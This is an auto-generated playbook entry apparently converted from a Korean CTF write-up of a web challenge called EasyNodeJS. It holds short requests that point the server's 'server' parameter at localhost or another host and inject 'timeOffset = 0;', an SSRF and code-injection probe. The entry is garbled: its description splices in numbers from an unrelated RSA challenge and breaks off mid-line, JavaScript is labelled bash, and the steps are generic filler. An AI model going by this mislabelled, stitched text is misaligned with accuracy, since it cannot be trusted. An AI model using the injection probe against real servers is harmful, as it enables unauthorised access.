---
id: a0v3r-internal-ctf-2019-3st-11686-easynodejs
name: A0V3R Internal CTF 2019 - 자라 (3st, 11686) - EasyNodeJS
description: 문제 OUTPUT=28336271723625621400291915357380763047064901306592659101764007220442435993543615201281123628212671635829827576818360202632219005819369981113781936503583514514667620727048628573682121139828219924297734067647850077629307611423438246495379152015625* py p=9362893924416558817005731809304460976889385237000925600765012220159637608700278966502663257941313762558839734285246761987286904048216823537965888005151007 q=11042915926827111565131781204181357103947359064126992182834478941284965841475256440177445872052699945700430202124583380673901333315363380500614636054853329 e=2 n=p*q from binascii i
category: pwn
triggers: [advncd, general, binary_exploitation, a0v3r, internal, ctf, easynodejs]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 50
network: true
validation: imported
source_playbook: junhoyeo-writeups-037845c65fa393
source_type: technique
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# A0V3R Internal CTF 2019 - 자라 (3st, 11686) - EasyNodeJS

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `junhoyeo-writeups-037845c65fa393.json` (`TECH-51F73DF817C912A1`)
**Source validation:** `imported`

## When to use

- advncd
- general
- binary_exploitation

## Steps

### 1. Recognize EasyNodeJS

사이트에 접속하면 위와 같은 코드가 있다.

### 2. EasyNodeJS

Apply the documented easynodejs technique with challenge-specific parameters and inspect the result.

```bash
var formData = new FormData();
formData.append('server', 'http://127.0.0.1:${port}/timeserver');
formData.append('timezone', document.getElementById('timezone').value);

var req = new XMLHttpRequest();
req.open('POST', '/time', false);
req.send(formData);
```

### 3. EasyNodeJS (implementation 2)

Apply the documented easynodejs technique with challenge-specific parameters and inspect the result.

```python
import requests
r = requests.post('http://{target_ip}:1357/time', data={
    'server': 'http://example.com',
    'timezone': '0'
})
print(r.text)
```

### 4. EasyNodeJS (implementation 3)

Apply the documented easynodejs technique with challenge-specific parameters and inspect the result. Documented artifact: { "command": "timeOffset = 0;" }

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
